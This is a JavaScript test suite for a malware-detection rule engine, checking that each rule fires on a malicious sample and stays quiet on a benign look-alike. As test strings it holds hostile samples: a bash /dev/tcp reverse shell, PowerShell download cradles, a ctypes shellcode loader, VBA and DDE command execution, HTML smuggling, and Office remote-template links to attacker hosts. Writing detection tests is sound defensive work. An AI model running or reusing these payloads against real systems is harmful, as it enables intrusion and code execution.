'use strict';
// yara-rules-precision.test.js — bundled rules that used to fire on benign
// files: each case pins one true positive and the benign shape that must
// stay quiet.

const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { loadModules } = require('../helpers/load-bundle.js');

const { YaraEngine } = loadModules(['src/constants.js', 'src/yara-engine.js'], { expose: ['YaraEngine'] });
const RULES_DIR = path.join(__dirname, '..', '..', 'src', 'rules');
const source = fs.readdirSync(RULES_DIR).sort().map(f => fs.readFileSync(path.join(RULES_DIR, f), 'utf8')).join('\n');
const parsed = YaraEngine.parseRules(source);
const rules = parsed.rules || parsed;

function fired(bytes, formatTag) {
  const buf = typeof bytes === 'string' ? Uint8Array.from(Buffer.from(bytes, 'latin1')) : bytes;
  return new Set(Array.from(YaraEngine.scan(buf, rules, { context: { formatTag } }), r => r.ruleName));
}
const utf8 = s => Uint8Array.from(Buffer.from(s, 'utf8'));
const utf16 = s => Uint8Array.from(Buffer.from(s, 'utf16le'));

test('Right_To_Left_Override: RLO before an executable extension', () => {
  assert.ok(fired(utf8('attachment: invoice\u202Efdp.exe\n'), 'plaintext').has('Right_To_Left_Override'));
  assert.ok(fired(utf16('invoice\u202Egnp.scr'), 'lnk').has('Right_To_Left_Override'));
});

test('Right_To_Left_Override: stray U+202E bytes are not spoofing', () => {
  // Binary data contains E2 80 AE by chance; RTL text uses it legitimately.
  assert.ok(!fired(Uint8Array.of(0x89, 0x50, 0x4E, 0x47, 0xE2, 0x80, 0xAE, 0x00, 0x13), 'image').has('Right_To_Left_Override'));
  assert.ok(!fired(utf8('\u202Eשלום world\u202C and a readme.txt'), 'plaintext').has('Right_To_Left_Override'));
});

test('PDF_AutoOpen_Action: needs an active action, not just an initial view', () => {
  const view = '%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction [3 0 R /Fit] >> endobj\n';
  assert.ok(!fired(view, 'pdf').has('PDF_AutoOpen_Action'));
  const js = '%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 5 0 R >> endobj\n5 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj\n';
  assert.ok(fired(js, 'pdf').has('PDF_AutoOpen_Action'));
  const launch = '%PDF-1.4\n1 0 obj << /AA << /O 6 0 R >> >> endobj\n6 0 obj << /S /Launch /F (cmd.exe) >> endobj\n';
  assert.ok(fired(launch, 'pdf').has('PDF_AutoOpen_Action'));
});

// Minimal ELF: magic, e_type at offset 16 (1 = relocatable / .ko, 2 = exec,
// 3 = shared), then whatever strings the case needs.
function elf(type, ...strings) {
  const head = new Uint8Array(64);
  head.set([0x7F, 0x45, 0x4C, 0x46, 2, 1, 1]);
  head[16] = type;
  return Uint8Array.from([...head, ...Buffer.from('\0' + strings.join('\0') + '\0', 'latin1')]);
}

test('Embedded_PE_Header: needs a real PE header, not just MZ', () => {
  const img = new Uint8Array(1024);
  img.set([0x89, 0x50, 0x4E, 0x47]);
  img.set([0x4D, 0x5A], 200);                       // stray MZ
  assert.ok(!fired(img, 'image').has('Embedded_PE_Header'));
  img.set([0x4D, 0x5A], 400); img[400 + 0x3C] = 0x80; img.set([0x50, 0x45, 0, 0], 400 + 0x80);
  assert.ok(fired(img, 'image').has('Embedded_PE_Header'));
  assert.ok(!fired(img, 'zip').has('Embedded_PE_Header'), 'archives hold executables legitimately');
  assert.ok(!fired(img, 'elf').has('Embedded_PE_Header'), 'EFI stubs inside ELF tools');
});

test('ELF_Reverse_Shell: a target, not a bare /dev/tcp feature', () => {
  assert.ok(fired(elf(2, 'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1'), 'elf').has('ELF_Reverse_Shell'));
  assert.ok(fired(elf(2, 'socket', 'connect', 'dup2', 'execve', '/bin/sh'), 'elf').has('ELF_Reverse_Shell'));
  // bash itself: implements /dev/tcp, links the same calls, and is big.
  const bashLike = Uint8Array.from([...elf(2, '/dev/tcp/', 'socket', 'connect', 'dup2', 'execve', '/bin/sh'), ...new Uint8Array(300 * 1024)]);
  assert.ok(!fired(bashLike, 'elf').has('ELF_Reverse_Shell'));
});

test('ELF_Kernel_Module_Rootkit: only kernel modules touching the syscall table', () => {
  assert.ok(fired(elf(1, '__this_module', 'sys_call_table'), 'elf').has('ELF_Kernel_Module_Rootkit'));
  assert.ok(fired(elf(1, '__this_module', 'kallsyms_lookup_name', 'list_del'), 'elf').has('ELF_Kernel_Module_Rootkit'));
  // kmod / perf: executables that load modules and read kallsyms.
  assert.ok(!fired(elf(3, 'init_module', 'finit_module', 'kallsyms_lookup_name', '__this_module'), 'elf').has('ELF_Kernel_Module_Rootkit'));
});

test('ELF_Container_Escape and ELF_BPF_Rootkit: primitives, not runtime vocabulary', () => {
  assert.ok(fired(elf(2, 'release_agent', 'notify_on_release'), 'elf').has('ELF_Container_Escape'));
  assert.ok(!fired(elf(2, 'docker', 'kubernetes', 'mount', 'chroot', '/proc/sysrq-trigger', 'CAP_SYS_ADMIN'), 'elf').has('ELF_Container_Escape'));
  assert.ok(fired(elf(2, 'bpf_probe_write_user'), 'elf').has('ELF_BPF_Rootkit'));
  assert.ok(!fired(elf(2, 'bpf_probe_read', 'tracepoint', 'kprobe', 'BPF_PROG_LOAD'), 'elf').has('ELF_BPF_Rootkit'));
});

test('PPAM_PPTM_AddIn and Office_Equation_Editor_CLSID', () => {
  const zip = name => Uint8Array.from(Buffer.from('PK\x03\x04' + '\0'.repeat(26) + name, 'latin1'));
  assert.ok(fired(zip('ppt/vbaProject.bin'), 'pptx').has('PPAM_PPTM_AddIn'));
  assert.ok(!fired(zip('word/vbaProject.bin'), 'docx').has('PPAM_PPTM_AddIn'));
  const ole = Uint8Array.from([0xD0, 0xCF, 0x11, 0xE0, ...Buffer.from('Equation.3')]);
  const hits = YaraEngine.scan(ole, rules, { context: { formatTag: 'doc' } }).filter(r => r.ruleName === 'Office_Equation_Editor_CLSID');
  assert.equal(hits.length, 1);
  assert.equal(hits[0].meta.severity, 'medium');
});

test('VBA shell rules: Shell with a variable argument', () => {
  const vba = src => Uint8Array.from(Buffer.from('PK\x03\x04\r\nAttribute VB_Name = "M"\r\n' + src, 'latin1'));
  const hit = fired(vba('Sub AutoOpen()\r\n  cmd = "powershell.exe -nop -w hidden"\r\n  Shell cmd, vbHide\r\nEnd Sub\r\n'), 'docx');
  assert.ok(hit.has('VBA_Shell_Execution'));
  assert.ok(hit.has('VBA_PowerShell_Invocation'));
  // Prose in a comment is not a call.
  assert.ok(!fired(vba("' Shell execution detection demo\r\nSub A()\r\nEnd Sub\r\n"), 'docx').has('VBA_Shell_Execution'));
});

test('JS obfuscation rules: adjacency, not presence', () => {
  const bundle = 'function a(s){return decodeURIComponent(escape(atob(s)))}\nconst f=String.fromCharCode;\nif(x)eval(y);\nnew Function("return this")();\nwindow.location.href=u;document.write(h);\nconst {exec}=require("child_process");exec(cmdLine);\n';
  const hits = fired(bundle, 'js');
  for (const r of ['JS_Obfuscated_Payload', 'JS_Deobfuscation_Heavy', 'JS_Location_Redirect_Obfuscated', 'JS_DocumentWrite_With_Obfuscation', 'NodeJS_Child_Process_Execution']) {
    assert.ok(!hits.has(r), r + ' fired on ordinary library code');
  }
  assert.ok(fired('eval(atob("YWxlcnQoMSk="));', 'js').has('JS_Obfuscated_Payload'));
  assert.ok(fired('Function(unescape("%61"))();\neval(function(p,a,c,k,e,d){return p}("x",1,1,[],0,{}));', 'js').has('JS_Deobfuscation_Heavy'));
  assert.ok(fired('window.location.href = atob("aHR0cHM6Ly9ldmlsLmV4YW1wbGUv");', 'html').has('JS_Location_Redirect_Obfuscated'));
  assert.ok(fired('document.write(unescape("%3Cscript%3E"));', 'html').has('JS_DocumentWrite_With_Obfuscation'));
  assert.ok(fired('const cp = require("child_process");\ncp.exec("powershell -nop -c iwr x")', 'js').has('NodeJS_Child_Process_Execution'));
});

test('SVG / HTML redirect rules need an external destination', () => {
  assert.ok(!fired('<svg xmlns:xlink="http://www.w3.org/1999/xlink"><use xlink:href="#a"/><a href="#b"/></svg>', 'svg').has('SVG_Redirect_Phish'));
  assert.ok(fired('<svg><a href="https://login.evil.example/"><rect/></a></svg>', 'svg').has('SVG_Redirect_Phish'));
  assert.ok(!fired('<html><meta http-equiv="refresh" content="0; url=pip_config.html"></html>', 'html').has('HTML_Meta_Redirect_Phish'));
  assert.ok(fired('<html><meta http-equiv="refresh" content="0; url=https://evil.example/"></html>', 'html').has('HTML_Meta_Redirect_Phish'));
});

test('General_Hex_Encoded_Shellcode needs shellcode markers', () => {
  const vec = '"' + '\\x00\\x01\\x02\\x03\\x04\\x05\\x06\\x07\\x08\\x09\\x0a\\x0b\\x0c\\x0d\\x0e\\x0f\\x10' + '"';
  assert.ok(!fired(vec, 'py').has('General_Hex_Encoded_Shellcode'));
  const sc = 'buf = b"\\xfc\\xe8\\x82\\x00\\x00\\x00\\x60\\x89\\xe5\\x31\\xc0\\x64\\x8b\\x50\\x30\\x8b\\x52"';
  assert.ok(fired(sc, 'py').has('General_Hex_Encoded_Shellcode'));
});

test('Python_Ctypes_Shellcode_Loader: allocate, copy, run', () => {
  const loader = 'import ctypes\nk=ctypes.windll.kernel32\nm=k.VirtualAlloc(None,n,0x3000,0x40)\nctypes.memmove(m,buf,n)\nk.CreateThread(None,0,m,None,0,None)\n';
  assert.ok(fired(loader, 'py').has('Python_Ctypes_Shellcode_Loader'));
  const linux = 'import ctypes, mmap\nm=mmap.mmap(-1,len(sc),prot=mmap.PROT_READ|mmap.PROT_WRITE|mmap.PROT_EXEC)\nctypes.memmove(addr,sc,len(sc))\nf=ctypes.CFUNCTYPE(None)(addr)\n';
  assert.ok(fired(linux, 'py').has('Python_Ctypes_Shellcode_Loader'));
  // Ordinary ctypes use: a buffer copy, no executable memory.
  assert.ok(!fired('import ctypes\nctypes.memmove(dst, src, n)\nlib = ctypes.CDLL("libc.so.6")\n', 'py').has('Python_Ctypes_Shellcode_Loader'));
});

test('OOXML relationship rules judge each relationship', () => {
  const rels = body => 'PK\x03\x04' + '\0'.repeat(26) + '<?xml version="1.0"?><Relationships>' + body + '</Relationships>';
  const R = (type, target, ext = ' TargetMode="External"') => `<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${type}" Target="${target}"${ext}/>`;
  const hits = b => fired(rels(b), 'docx');
  // Template on the author's own disk, ordinary hyperlinks: nothing.
  const benign = hits(R('attachedTemplate', 'file:///C:\\Users\\me\\Templates\\Normal.dotm') + R('hyperlink', 'https://example.com/') + R('oleObject', 'embeddings/oleObject1.bin', ''));
  for (const r of ['Office_Remote_Template_Injection', 'Office_External_OLE_Link', 'Office_External_Relationship']) assert.ok(!benign.has(r), r);
  assert.ok(hits(R('attachedTemplate', 'https://evil.example/t.dotm')).has('Office_Remote_Template_Injection'));
  assert.ok(hits(R('attachedTemplate', '\\\\203.0.113.5\\share\\t.dotm')).has('Office_Remote_Template_Injection'));
  assert.ok(hits(R('frame', 'http://evil.example/f.html')).has('Office_Remote_Template_Injection'));
  assert.ok(hits(R('oleObject', 'http://evil.example/p.rtf')).has('Office_External_OLE_Link'));
  assert.ok(hits(R('image', '\\\\attacker.example\\s\\a.png')).has('Office_External_Relationship'));
  // Attribute order doesn't matter.
  assert.ok(hits('<Relationship Target="https://evil.example/t.dotm" TargetMode="External" Id="r" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"/>').has('Office_Remote_Template_Injection'));
});

test('OOXML_DDE_Field_Code: DDE or remote include, not every field', () => {
  const doc = x => 'PK\x03\x04' + '\0'.repeat(26) + '<w:document><w:body><w:p><w:r>' + x + '</w:r></w:p></w:body></w:document>';
  assert.ok(fired(doc('<w:instrText xml:space="preserve"> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText>'), 'docx').has('OOXML_DDE_Field_Code'));
  assert.ok(fired(doc('<w:instrText> INCLUDEPICTURE "https://evil.example/p.png" \\* MERGEFORMATINET </w:instrText>'), 'docx').has('OOXML_DDE_Field_Code'));
  assert.ok(!fired(doc('<w:instrText> QUOTE "x" </w:instrText><w:instrText> PAGE </w:instrText><w:instrText> INCLUDEPICTURE "media/a.png" </w:instrText>'), 'docx').has('OOXML_DDE_Field_Code'));
});

test('PowerShell rules: the construct on one line, not words anywhere', () => {
  // A long admin module that mentions the pieces separately.
  const module = 'function Install { Invoke-WebRequest -Uri $u -OutFile $f }\n# docs mention Invoke-Expression\n' +
    '$sb = [ScriptBlock]::Create($text)\nStart-Process notepad -WindowStyle Hidden\ncopy a.txt b.txt\n$p = "%TEMP%"\n' +
    'Get-Command Clear-EventLog\n"wmic" -process; call; create\n';
  const hits = fired(module, 'ps1');
  for (const r of ['PowerShell_Download_Cradle', 'PS_ScriptBlock_Reflection_Create', 'PowerShell_Hidden_Window',
    'WMIC_Process_Create', 'Defender_Tampering']) assert.ok(!hits.has(r), r);
  assert.ok(fired('iex (New-Object Net.WebClient).DownloadString("http://x.invalid/a")', 'ps1').has('PowerShell_Download_Cradle'));
  assert.ok(fired('irm https://x.invalid/a.ps1 | iex', 'ps1').has('PowerShell_Download_Cradle'));
  assert.ok(fired('powershell.exe -nop -w hidden -c "Write-Host x"', 'bat').has('PowerShell_Hidden_Window'));
  assert.ok(fired('$m = [System.Management.Automation.ScriptBlock].GetMethod("Create")', 'ps1').has('PS_ScriptBlock_Reflection_Create'));
  assert.ok(fired('wmic /node:10.0.0.5 process call create "cmd /c calc"', 'bat').has('WMIC_Process_Create'));
  assert.ok(fired('Clear-EventLog -LogName Security', 'ps1').has('Defender_Tampering'));
});

test('HTML smuggling, VHD, JSE / VBE, Mirai: the real shapes', () => {
  const smuggle = '<script>var b=atob("UEsDBA==");var u=new Uint8Array(b.length);' +
    'var blob=new Blob([u]);var a=document.createElement("a");a.href=URL.createObjectURL(blob);' +
    'a.download="invoice.zip";a.click();</script>';
  assert.ok(fired(smuggle, 'html').has('HTML_Smuggling'));
  // API documentation mentions the same calls but never triggers a download.
  assert.ok(!fired('<p>new Blob(), URL.createObjectURL(), atob(), Uint8Array</p>', 'html').has('HTML_Smuggling'));

  const vhd = new Uint8Array(1024); vhd.set(Buffer.from('conectix'), 512);
  assert.ok(fired(vhd, 'plaintext').has('VHD_Disk_Image'));
  // A MIME database naming the magic in the middle of a large file.
  assert.ok(!fired('<x/>'.repeat(300) + '<glob pattern="*.vhd"/> conectix vhdxfile' + '<x/>'.repeat(300), 'plaintext').has('VHD_Disk_Image'));

  assert.ok(fired('#@~^XgAAAA==\\ko$K6,JCV^GJqAAAA==^#~@', 'vbs').has('Encoded_Script_File_JSE_VBE'));
  assert.ok(!fired('<mime-type type="text/vbscript.encode"><comment>VBScript.Encode</comment>', 'plaintext').has('Encoded_Script_File_JSE_VBE'));

  const elf = s => Uint8Array.from([0x7F, 0x45, 0x4C, 0x46, ...Buffer.from('\0'.repeat(60) + s, 'latin1')]);
  assert.ok(fired(elf('table_lock_val\0table_unlock_val\0'), 'elf').has('ELF_Mirai_Config'));
  assert.ok(!fired(elf('table_init\0.arc\0.x86\0'), 'elf').has('ELF_Mirai_Config'));
});
